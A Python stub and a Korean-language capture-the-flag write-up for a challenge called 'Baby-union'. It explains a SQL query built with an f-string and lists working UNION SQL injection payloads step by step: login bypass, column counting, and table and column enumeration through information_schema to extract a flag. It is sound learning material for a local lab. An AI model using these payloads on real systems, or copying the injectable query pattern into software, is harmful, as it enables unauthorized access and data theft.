import requests

TARGET = 'http://localhost:8080'

res = requests.post(TARGET + '/', data={'uid': 'a', 'upw': 'a'})
print(res.status_code)
print(res.text)

"""
[Baby-union] UNION SQL Injection 풀이

■ 취약점
  cur.execute(f"SELECT * FROM users WHERE uid='{uid}' and upw='{upw}';")
  → 입력을 f-string으로 SQL에 그대로 끼워 넣어서 SQL 인젝션 가능
  → 틀리면 화면이 그대로(Wrong! 안 보임), 성공하면 user.html(Hello ...)로 바뀜
  → user.html은 i[0], i[1], i[3]만 보여 줌 (i[2] = upw 자리는 숨김)

■ 입력한 것 (uid 칸, upw 칸은 아무 글자)

  [1] 실패한 시도
    '#                → uid='' 만 남음 → 결과 없음
    1'=1#             → (uid='1')=1 로 해석 → 결과 없음
    admin'or1='1#     → or1 붙어 있음 + #이 따옴표 안 → 서버 오류(500)

  [2] 로그인 우회
    admin'or 1='1'#

  [3] 칸 개수 찾기 (UNION은 위아래 칸 수가 같아야 함)
    admin'or 1='1' UNION select 1#          → 서버 오류
    admin'or 1='1' UNION select 1,2,3,4#    → 성공 → 4칸, 3번 자리는 안 보임

  [4] 테이블 이름 찾기
    admin'or 1='1' UNION select table_name,2,3,4 from information_schema.tables#
    → onlyflag 발견

  [5] 칸 이름 찾기
    admin'or 1='1' UNION select table_name, column_name, 3, 4 from information_schema.columns where table_name = 'onlyflag'#
    → idx, sname, svalue, sflag, sclose

  [6] 값 꺼내기
    admin'or 1='1' UNION select sflag, svalue, sflag, sclose from onlyflag#
    → flag = svalue + sflag + sclose 순서로 이어 붙이기
       (svalue = DH{ 로 시작, sclose = } 로 끝)

■ 배운 점
  - 따옴표 짝 맞추기: 서버가 연 ' 를 내 ' 로 닫고, 숫자 비교는 따옴표 없이, 끝은 # 으로 지우기
  - 순서: 로그인 우회 → 칸 개수 → 테이블 이름 → 칸 이름 → 값 꺼내기
"""